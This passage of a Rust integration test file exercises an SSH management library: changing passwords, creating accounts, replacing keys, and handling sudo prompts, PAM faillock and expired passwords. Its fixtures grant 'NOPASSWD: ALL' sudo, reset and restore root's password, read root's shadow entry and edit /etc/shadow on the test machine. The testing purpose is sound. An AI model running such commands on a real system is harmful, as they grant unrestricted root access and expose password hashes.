    std::fs::write(format!("/etc/sudoers.d/ess-test-{}", fx.sshd.user), format!("{} ALL=(ALL) NOPASSWD: ALL\n", fx.sshd.user)).unwrap();
    let t = Timeouts::default();
    let old = new_password_entry("pw", SUDO_PW, 1).unwrap();
    let r = rt().block_on(change_login_password(&fx.server, &old, &[], "Fresh-Pass-3x", Some("whatever-this-is"), t)).unwrap();
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    assert!(password_login_works(&fx, "Fresh-Pass-3x") && !password_login_works(&fx, SUDO_PW));
}

#[test]
fn a_key_login_or_a_bad_new_password_is_refused_before_the_server_is_touched() {
    use ess_core::keys::new_password_entry;
    use ess_ssh::change_login_password;
    let Some(fx) = change_fixture() else { return };
    let t = Timeouts::default();
    let old = new_password_entry("pw", SUDO_PW, 1).unwrap();
    assert!(rt().block_on(change_login_password(&fx.server, &fx.key, &[], "New-Pass-1x", Some(SUDO_PW), t)).is_err(), "a key entry is not a password");
    assert!(rt().block_on(change_login_password(&fx.server, &old, &[], "two\nlines", Some(SUDO_PW), t)).is_err());
    assert!(rt().block_on(change_login_password(&fx.server, &old, &[], "", Some(SUDO_PW), t)).is_err());
    assert!(password_login_works(&fx, SUDO_PW));
}

// ---- nothing is left behind after connections are closed ----------------------------------------

/// (resident memory in KB, open file descriptors, threads) of this very process (Linux).
fn footprint() -> (u64, usize, usize) {
    let statm = std::fs::read_to_string("/proc/self/statm").unwrap();
    let pages: u64 = statm.split_whitespace().nth(1).unwrap().parse().unwrap();
    let fds = std::fs::read_dir("/proc/self/fd").unwrap().count();
    let status = std::fs::read_to_string("/proc/self/status").unwrap();
    let threads = status.lines().find_map(|l| l.strip_prefix("Threads:")).unwrap().trim().parse().unwrap();
    (pages * 4, fds, threads)
}

/// Opening and closing terminals and folder panels over and over must not grow memory, sockets or threads:
/// whatever a connection needed is released when it is closed.
#[test]
fn closing_terminals_and_folder_panels_releases_everything() {
    let Some(u) = up_fixture() else { return };
    let rt = rt();
    let t = Timeouts::default();
    let cycle = || {
        rt.block_on(async {
            let mut o = open_terminal_with(&u.server, &u.key, &[], 80, 24, t, OpenOptions::default()).await.unwrap();
            o.handle.write(b"echo MEMCHECK-$((6*7))\n".to_vec()).await.unwrap();
            let mut out = String::new();
            read_until(&mut o.events, &mut out, "MEMCHECK-42").await;
            o.handle.close().await;
            drop(o);
            let b = Browser::open(&u.server, &u.key, &[], t).await.unwrap();
            let _ = b.list(b.home()).await.unwrap();
            b.close().await;
        })
    };
    for _ in 0..15 {
        cycle();
    }
    std::thread::sleep(Duration::from_millis(500));
    let (rss0, fds0, thr0) = footprint();
    const ROUNDS: usize = 120;
    for _ in 0..ROUNDS {
        cycle();
    }
    std::thread::sleep(Duration::from_millis(500));
    let (rss1, fds1, thr1) = footprint();
    eprintln!("after {ROUNDS} more open/close rounds: rss {rss0} KB -> {rss1} KB, fds {fds0} -> {fds1}, threads {thr0} -> {thr1}");
    assert!(fds1 <= fds0 + 2, "sockets/files leaked: {fds0} -> {fds1}");
    assert!(thr1 <= thr0 + 2, "threads leaked: {thr0} -> {thr1}");
    assert!(rss1 < rss0 + 8 * 1024, "memory grew by {} KB over {ROUNDS} rounds", rss1.saturating_sub(rss0));
}

#[test]
fn another_accounts_password_is_changed_proven_and_can_be_checked() {
    // `essregacct` may log in with a password; `essregblock` exists but sshd does not let it in
    let Some(fx) = change_fixture_with("PasswordAuthentication yes\nAllowUsers essregacct") else { return };
    let acct = "essregacct";
    sh(&format!("id {acct} >/dev/null 2>&1 || useradd -m -s /bin/sh {acct}"));
    sh(&format!("echo '{acct}:Old-pass-1' | chpasswd"));
    let t = Timeouts::default();
    let check = |pw: &str| rt().block_on(ess_ssh::check_account_login(&fx.server, &fx.key, &[], acct, pw, t)).unwrap();
    assert!(check("Old-pass-1"), "the registered password matches the server");
    assert!(!check("Wrong-pass-9"), "a wrong password does not");
    // no sudo password: nothing happens
    let r = rt().block_on(ess_ssh::change_account_password(&fx.server, &fx.key, &[], acct, "New-pass-2", Some("not-the-sudo-password"), t)).unwrap();
    assert_eq!(r.outcome, ess_ssh::ChangeOutcome::NotApplied, "{}", r.detail);
    assert!(check("Old-pass-1"), "the old password still works");
    // with the right sudo password it is changed, proven and logs in
    let r = rt().block_on(ess_ssh::change_account_password(&fx.server, &fx.key, &[], acct, "New-pass-2", Some(SUDO_PW), t)).unwrap();
    assert_eq!(r.outcome, ess_ssh::ChangeOutcome::Applied, "{}", r.detail);
    assert!(r.detail.contains("로그인되는 것까지"), "{}", r.detail);
    assert!(check("New-pass-2") && !check("Old-pass-1"));
    // an account that does not exist is refused, not invented
    let r = rt().block_on(ess_ssh::change_account_password(&fx.server, &fx.key, &[], "no-such-acct", "New-pass-2", Some(SUDO_PW), t)).unwrap();
    assert_eq!(r.outcome, ess_ssh::ChangeOutcome::NotApplied, "{}", r.detail);
    // an account sshd keeps out: the change is still proven, by the server's own password record
    sh("id essregblock >/dev/null 2>&1 || useradd -m -s /bin/sh essregblock");
    sh("echo 'essregblock:Old-pass-1' | chpasswd");
    assert!(!rt().block_on(ess_ssh::check_account_login(&fx.server, &fx.key, &[], "essregblock", "Old-pass-1", t)).unwrap());
    let r = rt().block_on(ess_ssh::change_account_password(&fx.server, &fx.key, &[], "essregblock", "New-pass-2", Some(SUDO_PW), t)).unwrap();
    assert_eq!(r.outcome, ess_ssh::ChangeOutcome::Applied, "{}", r.detail);
    assert!(r.detail.contains("기록이 달라진"), "{}", r.detail);
    sh(&format!("userdel -r {acct} 2>/dev/null; userdel -r essregblock 2>/dev/null; true"));
}

#[test]
fn a_new_account_can_be_made_and_given_a_key_of_its_own_that_can_be_replaced() {
    // `essnewacct` is allowed to log in (keys only is fine); it does not exist yet
    let Some(fx) = change_fixture_with("PubkeyAuthentication yes\nAllowUsers essnewacct") else { return };
    let acct = "essnewacct";
    sh(&format!("userdel -r {acct} 2>/dev/null; true"));
    let t = Timeouts::default();
    // making it: refused without the sudo password, done with it, refused a second time
    let r = rt().block_on(ess_ssh::account_create(&fx.server, &fx.key, &[], acct, Some("not-the-sudo-password"), t)).unwrap();
    assert_eq!(r.outcome, ess_ssh::ChangeOutcome::NotApplied, "{}", r.detail);
    let r = rt().block_on(ess_ssh::account_create(&fx.server, &fx.key, &[], acct, Some(SUDO_PW), t)).unwrap();
    assert_eq!(r.outcome, ess_ssh::ChangeOutcome::Applied, "{}", r.detail);
    let r = rt().block_on(ess_ssh::account_create(&fx.server, &fx.key, &[], acct, Some(SUDO_PW), t)).unwrap();
    assert_eq!(r.outcome, ess_ssh::ChangeOutcome::NotApplied, "{}", r.detail);
    assert!(r.detail.contains("이미"), "{}", r.detail);
    // (a new account has no password yet, which sshd treats as locked: the password is set right after, as the app does)
    let r = rt().block_on(ess_ssh::change_account_password(&fx.server, &fx.key, &[], acct, "New-pass-2", Some(SUDO_PW), t)).unwrap();
    assert_eq!(r.outcome, ess_ssh::ChangeOutcome::Applied, "{}", r.detail);
    // its own key: installed, and the new key logs in
    let k1 = generate_key("acct-1", 1_700_000_000).unwrap();
    let r = rt().block_on(ess_ssh::account_key_set(&fx.server, &fx.key, &[], acct, &k1, None, Some(SUDO_PW), t)).unwrap();
    assert_eq!(r.outcome, ess_ssh::ChangeOutcome::Applied, "{}", r.detail);
    assert!(r.detail.contains("로그인되는 것까지"), "{}", r.detail);
    let file = std::fs::read_to_string(format!("/home/{acct}/.ssh/authorized_keys")).unwrap();
    assert!(file.contains(k1.public_openssh.trim()));
    // replaced: the new key is there, the old one is gone, and only the new one logs in
    let k2 = generate_key("acct-2", 1_700_000_001).unwrap();
    let r = rt().block_on(ess_ssh::account_key_set(&fx.server, &fx.key, &[], acct, &k2, Some(k1.public_openssh.trim()), Some(SUDO_PW), t)).unwrap();
    assert_eq!(r.outcome, ess_ssh::ChangeOutcome::Applied, "{}", r.detail);
    let file = std::fs::read_to_string(format!("/home/{acct}/.ssh/authorized_keys")).unwrap();
    assert!(file.contains(k2.public_openssh.trim()) && !file.contains(k1.public_openssh.trim()), "{file}");
    let mut as_acct = fx.server.clone();
    as_acct.user = acct.to_string();
    assert!(rt().block_on(ess_ssh::check_login(&as_acct, &k2, &[], t)).is_ok());
    assert!(rt().block_on(ess_ssh::check_login(&as_acct, &k1, &[], t)).is_err(), "the old key no longer logs in");
    // the file belongs to the account and nobody else can read it
    let meta = std::fs::metadata(format!("/home/{acct}/.ssh/authorized_keys")).unwrap();
    use std::os::unix::fs::MetadataExt;
    assert_eq!(meta.mode() & 0o777, 0o600);
    sh(&format!("userdel -r {acct} 2>/dev/null; true"));
}

#[test]
fn stored_passwords_are_compared_with_the_servers_records() {
    let Some(fx) = change_fixture_with("PubkeyAuthentication yes\nAllowUsers essverify essverify2") else { return };
    let (a, b) = ("essverify", "essverify2");
    sh(&format!("userdel -r {a} 2>/dev/null; userdel -r {b} 2>/dev/null; true"));
    let t = Timeouts::default();
    for u in [a, b] {
        let r = rt().block_on(ess_ssh::account_create(&fx.server, &fx.key, &[], u, Some(SUDO_PW), t)).unwrap();
        assert_eq!(r.outcome, ess_ssh::ChangeOutcome::Applied, "{}", r.detail);
    }
    let r = rt().block_on(ess_ssh::change_account_password(&fx.server, &fx.key, &[], a, "Verify-pass-1!", Some(SUDO_PW), t)).unwrap();
    assert_eq!(r.outcome, ess_ssh::ChangeOutcome::Applied, "{}", r.detail);
    // `b` keeps no password: it stays locked
    let items = vec![(a.to_string(), "Verify-pass-1!".to_string()), (b.to_string(), "whatever-1".to_string()), ("essnosuchuser".to_string(), "x-1".to_string())];
    let got = rt().block_on(ess_ssh::verify_account_passwords(&fx.server, &fx.key, &[], &items, Some(SUDO_PW), t)).unwrap().expect("root is available, so the check runs");
    let state = |u: &str| got.iter().find(|c| c.user == u).map(|c| c.state.clone());
    assert_eq!(state(a).as_deref(), Some("ok"), "{got:?}");
    assert_eq!(state(b).as_deref(), Some("locked"), "{got:?}");
    // a different stored value is a mismatch, a wrong sudo password cannot read the records at all
    let wrong = vec![(a.to_string(), "Not-the-password-2".to_string())];
    let got = rt().block_on(ess_ssh::verify_account_passwords(&fx.server, &fx.key, &[], &wrong, Some(SUDO_PW), t)).unwrap().unwrap();
    assert_eq!(got[0].state, "mismatch", "{got:?}");
    let denied = rt().block_on(ess_ssh::verify_account_passwords(&fx.server, &fx.key, &[], &wrong, Some("not-the-sudo-password"), t));
    assert!(matches!(denied, Ok(None)) || denied.is_err(), "{denied:?}");
    sh(&format!("userdel -r {a} 2>/dev/null; userdel -r {b} 2>/dev/null; true"));
}

#[test]
fn how_sshd_treats_each_account_is_read_from_the_servers_own_sshd() {
    // the script asks the machine's own sshd (`sshd -T -C user=…`, default config), not the test sshd: all that can be
    // checked is that every asked-for account gets its own block with the login settings in it
    let Some(fx) = change_fixture_with("PubkeyAuthentication yes") else { return };
    let t = Timeouts::default();
    let users = vec!["root".to_string(), "nobody".to_string()];
    let Some(got) = rt().block_on(ess_ssh::account_login_rules(&fx.server, &fx.key, &[], &users, Some(SUDO_PW), t)).unwrap() else {
        eprintln!("skipped: this machine's sshd cannot print its settings here (no host keys or no default config)");
        return;
    };
    assert_eq!(got.iter().map(|r| r.user.as_str()).collect::<Vec<_>>(), vec!["root", "nobody"], "{got:?}");
    for r in &got {
        assert!(r.values.iter().any(|(k, _)| k == "pubkeyauthentication"), "{r:?}");
        assert!(r.values.iter().any(|(k, _)| k == "passwordauthentication"), "{r:?}");
    }
    // an odd name is refused before anything runs
    assert!(rt().block_on(ess_ssh::account_login_rules(&fx.server, &fx.key, &[], &["a b".to_string()], Some(SUDO_PW), t)).is_err());
}

#[test]
fn an_account_whose_sudo_needs_no_password_is_read_with_administrator_rights() {
    // a sandbox's login account has `NOPASSWD: ALL`: the account list must not ask for a password it does not need
    let Some(fx) = change_fixture_with("PubkeyAuthentication yes") else { return };
    let tm = Timeouts::default();
    let a = rt().block_on(ess_ssh::account_list(&fx.server, &fx.key, &[], None, tm)).unwrap();
    assert!(!a.privileged, "a sudo that asks for a password is not used without one");
    std::fs::write(format!("/etc/sudoers.d/ess-test-{}", fx.sshd.user), format!("{} ALL=(ALL) NOPASSWD: ALL\n", fx.sshd.user)).unwrap();
    sh(&format!("chmod 440 /etc/sudoers.d/ess-test-{}", fx.sshd.user));
    let a = rt().block_on(ess_ssh::account_list(&fx.server, &fx.key, &[], None, tm)).unwrap();
    assert!(a.privileged && !a.accounts.is_empty(), "{:?} {}", a.admin, a.accounts.len());
    // and the SSH settings are read the same way: `sudo -S` with nothing on stdin is enough when no password is asked for
    let st = rt().block_on(ess_ssh::sshd_status(&fx.server, &fx.key, &[], None, tm)).unwrap();
    assert!(st.effective.is_some(), "{:?}", st.admin);
}

/// Failed logins `pam_faillock` has on record for `user`.
fn failures(user: &str) -> usize {
    let out = Command::new("faillock").args(["--user", user]).output().unwrap();
    String::from_utf8_lossy(&out.stdout).lines().filter(|l| l.trim_end().ends_with(" V")).count()
}

struct PamService(String);

impl Drop for PamService {
    fn drop(&mut self) {
        let _ = std::fs::remove_file(format!("/etc/pam.d/{}", self.0));
    }
}

/// One wrong `sudo` password is one failed login, however many parts of an operation want it, and no password is none.
/// The account gets a PAM service of its own that counts with `pam_faillock`; nothing else of the system changes.
fn counts_once(extra_rule: &str) {
    let Some(fx) = change_fixture() else { return };
    let user = fx.sshd.user.clone();
    let service = PamService(format!("ess-test-{user}"));
    // (a `sudo` built without PAM, as on Alpine, counts nothing)
    let has_faillock = Command::new("sh").args(["-c", "command -v faillock >/dev/null && sudo -V | grep -q \"Authentication methods: 'pam'\""]).status().unwrap().success();
    if !has_faillock {
        eprintln!("SKIP: no faillock here");
        return;
    }
    std::fs::write(
        format!("/etc/pam.d/{}", service.0),
        "auth required pam_faillock.so preauth deny=50\nauth [success=1 default=ignore] pam_unix.so\nauth [default=die] pam_faillock.so authfail deny=50\n\
         auth sufficient pam_faillock.so authsucc deny=50\naccount required pam_unix.so\nsession required pam_limits.so\n",
    )
    .unwrap();
    let rules = format!("/etc/sudoers.d/ess-test-{user}");
    std::fs::write(&rules, format!("{user} ALL=(ALL) ALL\nDefaults:{user} pam_service={}\n{}", service.0, extra_rule.replace("{u}", &user))).unwrap();
    if !Command::new("visudo").args(["-c", "-q", "-f", &rules]).status().is_ok_and(|s| s.success()) {
        eprintln!("SKIP: this sudo does not know the settings of the test");
        return;
    }
    let tm = Timeouts::default();
    let rt = rt();
    let (server, key) = (&fx.server, &fx.key);

    // no password: nothing is sent that could count, whatever is asked
    rt.block_on(ess_ssh::firewall_status(server, key, &[], None, tm)).unwrap();
    rt.block_on(ess_ssh::sshd_status(server, key, &[], None, tm)).unwrap();
    rt.block_on(ess_ssh::account_list(server, key, &[], None, tm)).unwrap();
    assert_eq!(rt.block_on(ess_ssh::admin_probe(server, key, &[], None, tm)).unwrap(), ess_ssh::Admin::NeedPassword);
    rt.block_on(ess_ssh::account_create(server, key, &[], "essnever", None, tm)).unwrap();
    let items = [("root".to_string(), "x".to_string())];
    assert!(rt.block_on(ess_ssh::verify_account_passwords(server, key, &[], &items, None, tm)).unwrap().is_none());
    assert!(rt.block_on(ess_ssh::account_login_rules(server, key, &[], &["root".to_string()], None, tm)).unwrap().is_none());
    assert_eq!(failures(&user), 0, "without a password");

    // a wrong one: the report runs three things at once, and the server hears it once
    let report = rt.block_on(ess_ssh::security_report(server, key, &[], Some("Wrong-pass-1"), tm)).unwrap();
    assert!(!report.privileged, "{:?}", report.admin);
    assert_eq!(report.admin, ess_ssh::Admin::WrongPassword);
    assert_eq!(failures(&user), 1, "the report");

    // and it is not sent again
    assert_eq!(rt.block_on(ess_ssh::admin_probe(server, key, &[], Some("Wrong-pass-1"), tm)).unwrap(), ess_ssh::Admin::WrongPassword);
    assert_eq!(rt.block_on(ess_ssh::sshd_status(server, key, &[], Some("Wrong-pass-1"), tm)).unwrap().admin, ess_ssh::Admin::WrongPassword);
    rt.block_on(ess_ssh::account_create(server, key, &[], "essnever", Some("Wrong-pass-1"), tm)).unwrap();
    assert!(rt.block_on(ess_ssh::verify_account_passwords(server, key, &[], &items, Some("Wrong-pass-1"), tm)).unwrap().is_none());
    assert_eq!(failures(&user), 1, "the same one again");

    // another wrong one is another single failure
    rt.block_on(ess_ssh::account_list(server, key, &[], Some("Wrong-pass-2"), tm)).unwrap();
    assert_eq!(failures(&user), 2, "another one");
    assert!(!Command::new("id").arg("essnever").output().unwrap().status.success());

    // the right one still works, and records nothing (a success clears the record)
    let list = rt.block_on(ess_ssh::account_list(server, key, &[], Some(SUDO_PW), tm)).unwrap();
    assert!(list.privileged, "{:?}", list.admin);
    assert_eq!(failures(&user), 0, "the right one");
}

#[test]
fn a_wrong_sudo_password_is_one_failed_login() {
    counts_once("");
}

/// The same where `sudo` insists on a terminal.
#[test]
fn a_wrong_sudo_password_on_a_terminal_is_one_failed_login() {
    counts_once("Defaults:{u} requiretty\n");
}

/// Puts root's password entry back as it was, however the test ends.
struct RootPassword(String);

impl RootPassword {
    fn set(password: &str) -> Self {
        let out = Command::new("getent").args(["shadow", "root"]).output().unwrap();
        let before = String::from_utf8(out.stdout).unwrap().split(':').nth(1).unwrap_or("*").to_string();
        sh(&format!("echo 'root:{password}' | chpasswd"));
        RootPassword(before)
    }
}

impl Drop for RootPassword {
    fn drop(&mut self) {
        let _ = Command::new("usermod").args(["-p", &self.0, "root"]).status();
    }
}

/// A sudoers file of the test's own that is read after every other one (the SUSE test machines switch `targetpw` off
/// for the other tests in a file of theirs, which would win over an earlier one).
struct LastSudoRule(String);

impl LastSudoRule {
    fn write(&self, text: &str) {
        std::fs::write(&self.0, text).unwrap();
        sh(&format!("chmod 440 {}", self.0));
    }
}

impl Drop for LastSudoRule {
    fn drop(&mut self) {
        let _ = std::fs::remove_file(&self.0);
    }
}

/// openSUSE and SLES: `sudo` asks for root's password, not the account's own.
#[test]
fn a_sudo_that_asks_for_roots_password_gets_the_kept_root_password() {
    const ROOT_PW: &str = "Root-pass-9";
    let Some(fx) = change_fixture() else { return };
    let _root = RootPassword::set(ROOT_PW);
    let flags = LastSudoRule(format!("/etc/sudoers.d/zzz-ess-test-{}", fx.sshd.user));
    // `targetpw` is what SUSE ships; `rootpw` asks the same of the person
    for flag in ["rootpw", "targetpw"] {
        flags.write(&format!("Defaults:{} {flag}\n", fx.sshd.user));
        let id = fx.server.id.clone();
        let probe = |typed: Option<&str>, root: Option<&str>| {
            ess_ssh::forget_sudo(&id);
            ess_ssh::set_root_password(&id, root);
            rt().block_on(ess_ssh::admin_probe(&fx.server, &fx.key, &[], typed, Timeouts::default())).unwrap()
        };
        assert_eq!(probe(Some(SUDO_PW), None), ess_ssh::Admin::WrongPassword, "the account's own is not what is asked for");
        assert!(ess_ssh::sudo_asks_root(&id));
        assert_eq!(probe(Some(SUDO_PW), Some(ROOT_PW)), ess_ssh::Admin::Sudo, "the kept root password goes to the root question");
        assert_eq!(probe(None, Some(ROOT_PW)), ess_ssh::Admin::Sudo, "no password of its own is needed");
        assert_eq!(probe(None, None), ess_ssh::Admin::NeedPassword);
        assert_eq!(probe(Some(ROOT_PW), None), ess_ssh::Admin::Sudo, "root's password kept as the sudo password keeps working");
        assert_eq!(probe(None, Some("Wrong-pass-9")), ess_ssh::Admin::WrongPassword);

        // the report is made with administrator rights, and says whose password this server wants
        ess_ssh::forget_sudo(&id);
        ess_ssh::set_root_password(&id, Some(ROOT_PW));
        let report = rt().block_on(ess_ssh::security_report(&fx.server, &fx.key, &[], None, Timeouts::default())).unwrap();
        assert!(report.privileged, "{:?} {:?}", report.admin, report.notes);
        assert!(report.asks_root);
    }

    let id = fx.server.id.clone();
    let probe = |typed: Option<&str>, root: Option<&str>| {
        ess_ssh::forget_sudo(&id);
        ess_ssh::set_root_password(&id, root);
        rt().block_on(ess_ssh::admin_probe(&fx.server, &fx.key, &[], typed, Timeouts::default())).unwrap()
    };
    // where `sudo` asks for the account's own password, a root password is never sent
    drop(flags);
    assert_eq!(probe(Some(SUDO_PW), Some("Wrong-pass-9")), ess_ssh::Admin::Sudo);
    assert!(!ess_ssh::sudo_asks_root(&id));
    ess_ssh::set_root_password(&id, None);
}

/// The server dialog keeps a new password only when this says the server has it.
#[test]
fn a_new_password_is_taken_only_when_the_server_has_it() {
    const ROOT_PW: &str = "Root-pass-9";
    let Some(fx) = change_fixture() else { return };
    let test = |user: Option<&str>, root: Option<&str>, kept: Option<&str>, kept_root: Option<&str>| {
        rt().block_on(ess_ssh::check_new_passwords(&fx.server, &fx.key, &[], user, root, kept, kept_root, Timeouts::default())).unwrap()
    };
    let _root = RootPassword::set(ROOT_PW);
    let flags = LastSudoRule(format!("/etc/sudoers.d/zzz-ess-test-{}", fx.sshd.user));
    // `sudo` asks for the account's own, for none at all, or for root's
    for rule in ["own", "nopasswd", "targetpw"] {
        match rule {
            "nopasswd" => flags.write(&format!("{} ALL=(ALL) NOPASSWD: ALL\n", fx.sshd.user)),
            "targetpw" => flags.write(&format!("Defaults:{u} targetpw\n{u} ALL=(ALL) ALL\n", u = fx.sshd.user)),
            _ => flags.write(&format!("Defaults:{} !targetpw\n", fx.sshd.user)),
        }
        let kept_root = (rule == "targetpw").then_some(ROOT_PW);
        let r = test(Some(SUDO_PW), Some(ROOT_PW), None, None);
        assert!(r.user.is_none() && r.root.is_none(), "{rule}: both right: {r:?}");
        let r = test(Some("Wrong-pass-9"), None, Some(SUDO_PW), kept_root);
        assert!(r.user.is_some(), "{rule}: a wrong account password: {r:?}");
        let r = test(None, Some("Wrong-pass-9"), Some(SUDO_PW), kept_root);
        assert!(r.root.is_some(), "{rule}: a wrong root password: {r:?}");
        let r = test(Some(SUDO_PW), None, Some("Old-pass-9"), kept_root);
        assert!(r.user.is_none(), "{rule}: the right one replaces a kept one that no longer works: {r:?}");
    }
    drop(flags);
    // an account without a password (root on Ubuntu as installed) has no right one
    sh("usermod -p '!' root");
    let r = test(None, Some(ROOT_PW), Some(SUDO_PW), None);
    assert!(r.root.is_some(), "root has no password: {r:?}");
    // signed in to with a password, which was then changed on the server: the new one still gets in to be tested
    let mut password_login = fx.key.clone();
    password_login.kind = ess_core::model::CredKind::Password;
    password_login.private_openssh = ess_core::model::Secret::new(SUDO_PW);
    sh(&format!("echo '{}:New-pass-9' | chpasswd", fx.sshd.user));
    let r = rt().block_on(ess_ssh::check_new_passwords(&fx.server, &password_login, &[], Some("New-pass-9"), None, Some(SUDO_PW), None, Timeouts::default())).unwrap();
    assert!(r.user.is_none(), "password login, changed on the server: {r:?}");
    // a server that cannot be reached says so, instead of judging the password
    let mut gone = fx.server.clone();
    gone.port = 1;
    assert!(rt().block_on(ess_ssh::check_new_passwords(&gone, &fx.key, &[], Some(SUDO_PW), None, None, None, Timeouts::default())).is_err());
}

// ---- hardened algorithm lists, and an expired password --------------------------------------

#[test]
fn servers_limited_to_the_nist_curves_or_aes128_gcm_are_reached() {
    for extra in ["KexAlgorithms ecdh-sha2-nistp256", "KexAlgorithms ecdh-sha2-nistp384", "KexAlgorithms ecdh-sha2-nistp521", "Ciphers aes128-gcm@openssh.com"] {
        let Some((_sshd, data, _)) = fixture_conf(None, &format!("{extra}\n")) else { return };
        let (server, key) = (data.servers[0].clone(), data.keys[0].clone());
        rt().block_on(cwd_tracking_installed(&server, &key, &[], Timeouts::default())).unwrap_or_else(|e| panic!("{extra}: {e}"));
    }
}

#[test]
fn a_server_with_no_algorithm_in_common_is_explained() {
    let key = generate_key("it", 1_700_000_000).unwrap();
    for (extra, option, theirs) in [("Ciphers aes128-cbc", "Ciphers", "aes128-cbc"), ("Ciphers aes128-ctr\nMACs hmac-sha1", "MACs", "hmac-sha1")] {
        let Some(sshd) = start_sshd_conf(&key.public_openssh, &format!("{extra}\n")) else { return };
        let e = rt().block_on(scan_host_key(&[], "127.0.0.1", sshd.port, Duration::from_secs(10))).map(|_| ()).unwrap_err().to_string();
        assert!(e.contains("겹치지 않아") && e.contains(option) && e.contains(theirs), "{extra}: {e}");
    }
}

/// What `passwd -e` leaves: the password has to be changed before anything else.
fn expire_password(user: &str) {
    sh(&format!("chage -d 0 {user} 2>/dev/null || sed -i 's/^\\({user}:[^:]*\\):[^:]*:/\\1:0:/' /etc/shadow"));
}

/// A server's sshd enforces an expired password on a key login through PAM; one built without PAM (Alpine) does not.
fn sshd_has_pam() -> bool {
    !Command::new("/usr/sbin/sshd").args(["-T", "-o", "UsePAM=yes"]).output().is_ok_and(|o| String::from_utf8_lossy(&o.stderr).contains("Unsupported option UsePAM"))
}

fn says_expired<T>(what: &str, r: Result<T, Error>) {
    let m = r.map(|_| ()).expect_err(what).to_string();
    assert!(m.contains("비밀번호가 만료되어"), "{what}: {m}");
}

#[test]
fn an_expired_password_is_said_in_plain_words() {
    let Some((sshd, data, _)) = fixture_conf(None, "UsePAM yes\n") else { return };
    if !sshd_has_pam() {
        return;
    }
    let (server, key) = (data.servers[0].clone(), data.keys[0].clone());
    expire_password(&sshd.user);
    let (rt, t) = (rt(), Timeouts::default());
    says_expired("a command", rt.block_on(cwd_tracking_installed(&server, &key, &[], t)));
    says_expired("the report", rt.block_on(ess_ssh::security_report(&server, &key, &[], None, t)));
    says_expired("the report with sudo", rt.block_on(ess_ssh::security_report(&server, &key, &[], Some("not-it"), t)));
    says_expired("the file screen", rt.block_on(Browser::open(&server, &key, &[], t)));
    let via = vec![ess_core::model::Hop { server: server.clone(), key: key.clone() }];
    says_expired("through it as a jump host", rt.block_on(cwd_tracking_installed(&server, &key, &via, t)));
    // the terminal is where it is changed: the server asks there
    rt.block_on(async {
        let (handle, mut rx) = open_terminal(&server, &key, &[], 80, 24, t).await.expect("terminal");
        let mut out = String::new();
        read_until(&mut rx, &mut out, "expired").await;
        handle.close().await;
    });
}

#[test]
fn an_expired_password_is_said_when_the_password_is_what_logs_in() {
    let Some((sshd, mut data, sid)) = fixture_conf(None, "PasswordAuthentication yes\n") else { return };
    let password = "Kd8!vQ2#mZ7pLx4w";
    sh(&format!("echo '{}:{password}' | chpasswd", sshd.user));
    let entry = ess_core::keys::new_password_entry("pw", password, 1_700_000_000).unwrap();
    let kid = data.add_key(entry);
    data.server_mut(&sid).unwrap().key_id = kid.clone();
    let (server, key) = (data.servers[0].clone(), data.key(&kid).unwrap().clone());
    let (rt, t) = (rt(), Timeouts::default());
    rt.block_on(cwd_tracking_installed(&server, &key, &[], t)).expect("before it expires");
    expire_password(&sshd.user);
    says_expired("password login", rt.block_on(cwd_tracking_installed(&server, &key, &[], t)));
}
